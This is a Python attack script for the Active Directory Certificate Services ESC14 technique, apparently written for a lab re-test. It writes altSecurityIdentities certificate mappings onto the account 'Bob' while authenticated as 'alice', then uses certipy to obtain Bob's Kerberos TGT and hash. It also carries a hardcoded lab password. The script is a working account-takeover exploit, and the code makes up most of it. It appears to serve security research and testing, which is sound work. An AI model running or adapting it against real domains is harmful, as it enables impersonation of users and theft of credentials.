#!/usr/bin/env python3
"""esc14.py - Wave 3 block 5, ESC14 mapping matrix (re-test item 30).

Takes a certificate (PFX or PEM/DER), writes one altSecurityIdentities mapping
at a time on CN=Bob as alice over LDAPS, authenticates with the certificate,
then clears the attribute.

  esc14.py <cert.pem|pfx> [form ...]
  esc14.py <cert.pem|pfx> --print          # build the strings, touch no DC

Forms (strong first, because item 30 is about the strong ones):
  issuerserial            X509:<I>{issuer encoded order}<SR>{serial, reversed bytes}
  issuerserial_certutil   same, issuer in certutil display order
  ski                     X509:<SKI>{hex}
  sha1pukey               X509:<SHA1-PUKEY>{SHA1 of the public key (SPKI)}
  sha1pukeybits           X509:<SHA1-PUKEY>{SHA1 of the subjectPublicKey BIT STRING}
  sha1cert                X509:<SHA1-PUKEY>{SHA1 of the whole certificate}
  issuersubject           X509:<I>{issuer}<S>{subject} (weak)
  issuersubject_certutil  same, both names in certutil display order (weak)
  subjectonly             X509:<S>{subject} (weak)
  subjectonly_certutil    same, certutil display order (weak)
  rfc822                  X509:<RFC822>{SAN email} (weak)

Every step is printed so the caller can keep the transcript as evidence.

String formats, and why the code looks the way it does
------------------------------------------------------
Microsoft, "KB5014754: Certificate-based authentication changes on Windows
domain controllers" (https://support.microsoft.com/en-us/topic/
kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16):

  * Six mappings, three weak (IssuerSubject, SubjectOnly, RFC822) and three
    strong (IssuerSerialNumber, SKI, SHA1PublicKey).
  * "Certain fields, such as Issuer, Subject, and Serial Number, are reported
    in a 'forward' format. You must reverse this format when you add the
    mapping string to the altSecurityIdentities attribute."
  * The serial reversal keeps byte order: "A1B2C3" becomes "C3B2A1", not
    "3C2B1A". The documented example is Issuer "CN=CONTOSO-DC-CA, DC=contoso,
    DC=com" plus SerialNumber "2B0000000011AC0000000012" producing
    "X509:<I>DC=com,DC=contoso,CN=CONTOSO-DC-CA<SR>1200000000AC11000000002B".

What "reported in a forward format" means concretely was checked against
certutil on this lab's CA-issued cert (evidence/02-config/2C/patched-0707/
alice.pfx): certutil -dump prints "Serial Number:
6800000022a08b5f60555b2465000000000022", which is the DER INTEGER content
octets of the serial in order. The mapping therefore needs those bytes
reversed, "22000000000065245B55605F8BA02200000068". Likewise certutil prints
the issuer leaf-first ("CN=LAB-CA01-CA, DC=lab, DC=local") while the certificate
encodes it root-first ("DC=local,DC=lab,CN=LAB-CA01-CA"), and the mapping uses
the encoded order. The two builders below cover both orders for the re-test:
the primary form is the encoded RDN order, _certutil is the display order.

  * SKI is "X509:<SKI>" + the subject key identifier in hex (KB table plus
    [MS-PKCA] 3.1.5.2.1.5, https://learn.microsoft.com/en-us/openspecs/
    windows_protocols/ms-pkca/95c6f0e3-3565-41d7-80ed-2333c4c5e107).
  * SHA1PublicKey is "X509:<SHA1-PUKEY>" + hex. [MS-PKCA] calls it the "SHA1
    Hash of Public Key" and the KB names the mapping X509SHA1PublicKey, so the
    primary value here is the SHA1 of the DER SubjectPublicKeyInfo. That is
    not what the ESC14 post does: Knudsen builds the value from certutil's
    "Cert Hash(sha1)", which is the thumbprint of the whole certificate, and
    his example value differs from the certificate's SKI. The ambiguity is
    real and unresolved (see results/esc14.md, finding 5), so the driver
    offers three candidate values under the same tag: sha1pukey (SPKI),
    sha1pukeybits (subjectPublicKey BIT STRING, i.e. RFC 5280 key identifier
    method 1) and sha1cert (whole-certificate thumbprint, the post's reading).
    The old driver hashed the PKCS#1 RSAPublicKey, which equals the SKI for RSA
    and is the defect recorded in the post.
  * The weak IssuerSubject tag is "<I>...<S>...", SubjectOnly is "<S>...",
    RFC822 is "<RFC822>...". Note that "<S>" in IssuerSubject means Subject;
    IssuerSerialNumber uses "<SR>", and using "<S>" there silently produces an
    IssuerSubject mapping whose subject is a hex string (the item 30 defect).

Hex digits are written uppercase. Matching of hex values is not case
sensitive in practice (the lab's uppercase SKI matched on 20348.587 and 707),
but keeping one case makes transcripts diffable.
"""
import hashlib
import os
import subprocess
import sys
import time

from cryptography import x509
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.serialization import pkcs12

DC = "10.0.0.10"
BOB_DN = "CN=Bob,CN=Users,DC=lab,DC=local"
OUT = "/home/labuser/h19/esc14"
MKPFX = "/home/labuser/h19/esc14/alice-esc14.pfx"

STRONG_FORMS = [
    "issuerserial",
    "issuerserial_certutil",
    "ski",
    "sha1pukey",
    "sha1pukeybits",
    "sha1cert",
]
WEAK_FORMS = [
    "issuersubject",
    "issuersubject_certutil",
    "subjectonly",
    "subjectonly_certutil",
    "rfc822",
]
ALL_FORMS = STRONG_FORMS + WEAK_FORMS


def say(msg):
    print(f"\n[{time.strftime('%H:%M:%S')}] ==== {msg} ====", flush=True)


def load_cert(path):
    with open(path, "rb") as f:
        data = f.read()
    try:
        _key, cert, _ca = pkcs12.load_key_and_certificates(data, b"")
        if cert is not None:
            return cert
    except Exception:
        pass
    if data.startswith(b"-----BEGIN"):
        return x509.load_pem_x509_certificate(data)
    return x509.load_der_x509_certificate(data)


# --------------------------------------------------------------------------
# Pure builders. No LDAP, no filesystem, no subprocess: imported by
# test_esc14.py, so they stay free of driver state.
# --------------------------------------------------------------------------


def dn_encoded(name: x509.Name) -> str:
    """DN in the order the certificate encodes the RDNs (issuer/serial rule).

    cryptography iterates ``Name.rdns`` in encoded order (root-first for a
    CA-issued certificate: DC=lab first). ``rfc4514_string()`` renders a
    single RDN, so multi-valued RDNs stay joined with "+" and escaped commas
    inside values stay escaped.
    """
    return ",".join(rdn.rfc4514_string() for rdn in name.rdns)


def dn_certutil(name: x509.Name) -> str:
    """DN in certutil display order (leaf-first), the order certutil prints."""
    return ",".join(reversed([rdn.rfc4514_string() for rdn in name.rdns]))


def serial_der_bytes(cert: x509.Certificate) -> bytes:
    """Serial as the DER INTEGER content octets, which is what certutil prints."""
    length = max(1, (cert.serial_number.bit_length() + 7) // 8)
    raw = cert.serial_number.to_bytes(length, "big")
    if raw[0] & 0x80:
        raw = b"\x00" + raw  # DER positive-INTEGER sign pad
    return raw


def serial_mapping_hex(cert: x509.Certificate) -> str:
    """Serial for altSecurityIdentities: DER bytes reversed, per KB5014754."""
    return serial_der_bytes(cert)[::-1].hex().upper()


def sha1_cert(cert: x509.Certificate) -> str:
    """SHA1 thumbprint of the whole DER certificate (certutil Cert Hash(sha1))."""
    der = cert.public_bytes(serialization.Encoding.DER)
    return hashlib.sha1(der).hexdigest().upper()


def sha1_public_key(cert: x509.Certificate) -> str:
    """SHA1 of the DER SubjectPublicKeyInfo: "the public key" as a structure."""
    spki = cert.public_key().public_bytes(
        serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo
    )
    return hashlib.sha1(spki).hexdigest().upper()


def sha1_key_identifier(cert: x509.Certificate) -> str:
    """SHA1 of the subjectPublicKey BIT STRING contents (RFC 5280 method 1)."""
    return x509.SubjectKeyIdentifier.from_public_key(cert.public_key()).digest.hex().upper()


def ski_hex(cert: x509.Certificate) -> str | None:
    try:
        ext = cert.extensions.get_extension_for_class(x509.SubjectKeyIdentifier)
    except x509.ExtensionNotFound:
        return None
    return ext.value.digest.hex().upper()


def san_email(cert: x509.Certificate) -> str:
    try:
        san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
    except x509.ExtensionNotFound:
        return ""
    values = san.get_values_for_type(x509.RFC822Name)
    return values[0] if values else ""


def mappings(cert: x509.Certificate) -> dict[str, str]:
    """Every mapping string this certificate can produce.

    Missing material yields "" so the driver can skip a form instead of
    writing a malformed value. Both DN orders are kept because the lab could
    not separate "KDC rule" from "how the certificate was encoded" (ESC14
    post, finding 6); the encoded order is the documented one.
    """
    issuer_enc = dn_encoded(cert.issuer)
    issuer_cu = dn_certutil(cert.issuer)

    subject_enc = dn_encoded(cert.subject) if len(cert.subject) else ""
    subject_cu = dn_certutil(cert.subject) if len(cert.subject) else ""

    serial = serial_mapping_hex(cert)
    ski = ski_hex(cert)
    email = san_email(cert)

    result = {
        # Strong forms: IssuerSerialNumber, SKI, SHA1PublicKey.
        "issuerserial": f"X509:<I>{issuer_enc}<SR>{serial}",
        "issuerserial_certutil": f"X509:<I>{issuer_cu}<SR>{serial}",
        "sha1pukey": f"X509:<SHA1-PUKEY>{sha1_public_key(cert)}",
        "sha1pukeybits": f"X509:<SHA1-PUKEY>{sha1_key_identifier(cert)}",
        "sha1cert": f"X509:<SHA1-PUKEY>{sha1_cert(cert)}",
        # Weak forms: IssuerSubject, SubjectOnly, RFC822.
        "rfc822": f"X509:<RFC822>{email}" if email else "",
    }
    result["ski"] = f"X509:<SKI>{ski}" if ski else ""
    result["issuersubject"] = (
        f"X509:<I>{issuer_enc}<S>{subject_enc}" if subject_enc else ""
    )
    result["issuersubject_certutil"] = (
        f"X509:<I>{issuer_cu}<S>{subject_cu}" if subject_cu else ""
    )
    result["subjectonly"] = f"X509:<S>{subject_enc}" if subject_enc else ""
    result["subjectonly_certutil"] = f"X509:<S>{subject_cu}" if subject_cu else ""
    return result


# --------------------------------------------------------------------------
# Driver
# --------------------------------------------------------------------------


def set_mapping(conn, value):
    from ldap3 import MODIFY_REPLACE

    if value is None or value == "":
        conn.modify(BOB_DN, {"altSecurityIdentities": [(MODIFY_REPLACE, [])]})
    else:
        conn.modify(BOB_DN, {"altSecurityIdentities": [(MODIFY_REPLACE, [value])]})
    return conn.result["description"]


def auth(pfx, label):
    env = dict(os.environ)
    env["KRB5CCNAME"] = f"/tmp/esc14-{label}.ccache"
    env["PATH"] = os.path.expanduser("~/.local/bin") + ":" + env.get("PATH", "")
    p = subprocess.run(
        ["certipy", "auth", "-pfx", pfx, "-dc-ip", DC, "-ns", DC,
         "-username", "bob", "-domain", "lab.local"],
        capture_output=True, text=True, env=env, timeout=180,
    )
    out = p.stdout + p.stderr
    for line in out.splitlines():
        if any(k in line for k in ("Got TGT", "Got hash", "KDC_ERR", "[-]", "[*] Using principal")):
            print("   " + line.strip())
    with open(f"{OUT}/auth-{label}.txt", "w") as f:
        f.write(out)
    return "Got TGT" in out


def print_mappings(cert, forms):
    m = mappings(cert)
    say("certificate")
    print(f"  subject : {dn_encoded(cert.subject) or '(empty)'}")
    print(f"  issuer  : {dn_encoded(cert.issuer)}")
    print(f"  serial  : {serial_mapping_hex(cert)} (reversed DER bytes)")
    print(f"  san email: {san_email(cert) or '(none)'}")
    say("computed mappings")
    for k in forms:
        print(f"  {k:22s} {m.get(k) or '(not available)'}")
    return m


def main():
    argv = [a for a in sys.argv[1:] if a != "--print"]
    print_only = "--print" in sys.argv[1:]
    if not argv:
        print("usage: esc14.py <cert.pfx|cert.pem> [form ...] [--print]")
        print(f"forms: {' '.join(ALL_FORMS)}")
        return 1
    certfile = argv[0]
    forms = argv[1:] or ALL_FORMS
    unknown = [f for f in forms if f not in ALL_FORMS]
    if unknown:
        print(f"unknown form(s): {', '.join(unknown)}")
        print(f"forms: {' '.join(ALL_FORMS)}")
        return 2
    cert = load_cert(certfile)
    m = print_mappings(cert, forms)
    if print_only:
        print("RESULT: ESC14_PRINT_DONE")
        return 0

    os.makedirs(OUT, exist_ok=True)
    from ldap3 import ALL, Connection, Server

    srv = Server(DC, port=636, use_ssl=True, get_info=ALL)
    conn = Connection(srv, user="alice@lab.local", password="P@ssw0rd-alice", auto_bind=True)
    print(f"  LDAPS bind as alice: {conn.result['description']}")

    results = {}
    for k in forms:
        val = m.get(k) or ""
        if not val:
            print(f"\n  SKIP {k}: not available from this certificate")
            results[k] = "skip"
            continue
        say(f"form {k}")
        print(f"  write: {val}")
        print(f"  ldap : {set_mapping(conn, val)}")
        ok = auth(MKPFX if os.path.exists(MKPFX) else certfile, k)
        results[k] = "TGT" if ok else "fail"
        print(f"  ldap clear: {set_mapping(conn, None)}")
    say("summary")
    for k, v in results.items():
        print(f"  {k:22s} {v}")
    conn.unbind()
    print("RESULT: ESC14_RUN_DONE")
    return 0


if __name__ == "__main__":
    sys.exit(main())
